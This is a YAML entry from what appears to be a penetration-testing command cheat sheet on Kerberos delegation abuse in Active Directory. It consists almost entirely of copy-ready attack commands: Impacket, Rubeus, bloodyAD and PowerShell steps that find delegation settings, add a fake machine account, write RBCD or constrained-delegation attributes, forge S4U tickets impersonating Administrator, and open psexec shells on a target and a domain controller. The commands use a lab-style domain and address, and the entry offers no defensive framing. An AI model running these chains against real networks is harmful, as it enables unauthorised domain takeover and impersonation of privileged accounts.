---
description: |
  Kerberos delegation abuse — exploit constrained and resource-based constrained delegation (RBCD) to impersonate users.
commands:
  - have: Credentials
    cmd: |
      # Find delegation settings
      impacket-findDelegation senshu.local/sec_user:'P@ssw0rd' -dc-ip 10.10.10.27

      # --- Constrained Delegation ---
      .\Rubeus.exe s4u /user:sec_user /rc4:NTHASH /impersonateuser:Administrator /msdsspn:cifs/TARGET.senshu.local /ptt

      # --- RBCD (need write access to msDS-AllowedToActOnBehalfOfOtherIdentity) ---
      # RBCD - create machine account 
      impacket-addcomputer senshu.local/sec_user:'P@ssw0rd' -computer-name 'FAKE01' -computer-pass 'FakePass123' -dc-ip 10.10.10.27

      # RBCD — configure delegation from fake computer to target
      impacket-rbcd senshu.local/sec_user:'P@ssw0rd' -delegate-from 'FAKE01$' -delegate-to 'TARGET$' -dc-ip 10.10.10.27 -action write
      # or bloodyAD:
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 add rbcd 'TARGET$' 'FAKE01$'

      # RBCD — request service ticket via S4U
      impacket-getST senshu.local/'FAKE01$':'FakePass123' -spn cifs/TARGET.senshu.local -impersonate Administrator -dc-ip 10.10.10.27

      # Use the ticket
      export KRB5CCNAME=Administrator.ccache
      impacket-psexec senshu.local/Administrator@TARGET.senshu.local -k -no-pass

      # --- Constrained Delegation Setup via bloodyAD (needs SeEnableDelegationPrivilege) ---
      # Set the allowed-to-delegate-to service on the account
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 set object sec_user msDS-AllowedToDelegateTo -v 'cifs/DC01.senshu.local'

      # Enable protocol transition (S4U2Self — allows impersonating any user)
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 add uac sec_user -f TRUSTED_TO_AUTH_FOR_DELEGATION

      # Request service ticket impersonating Administrator via S4U
      impacket-getST senshu.local/sec_user -hashes :NTHASH -spn cifs/DC01.senshu.local -impersonate Administrator -dc-ip 10.10.10.27
      export KRB5CCNAME=Administrator.ccache
      impacket-psexec senshu.local/Administrator@DC01.senshu.local -k -no-pass
  - have: Shell
    cmd: |
      # RBCD from Windows
      Set-ADComputer TARGET -PrincipalsAllowedToDelegateToAccount FAKE01$

      # Enumerate delegation settings from Windows
      Get-ADObject -Filter {(msDS-AllowedToDelegateTo -ne "$null") -or (TrustedForDelegation -eq $true)} -Properties msDS-AllowedToDelegateTo,TrustedForDelegation | Select-Object Name,msDS-AllowedToDelegateTo,TrustedForDelegation

      .\Rubeus.exe s4u /user:FAKE01$ /rc4:NTHASH /impersonateuser:Administrator /msdsspn:cifs/TARGET.senshu.local /ptt
phase:
  - Exploitation
target_os:
  - Windows
services:
  - Active_Directory
  - Kerberos
  - LDAP
techniques:
  - Delegation_Abuse
references:
  - https://github.com/fortra/impacket
  - https://github.com/GhostPack/Rubeus
  - https://github.com/CravateRouge/bloodyAD
  - https://seriotonctf.github.io/BloodyAD-Cheatsheet/
  - https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/resource-based-constrained-delegation.html
  - https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/constrained-delegation.html
---
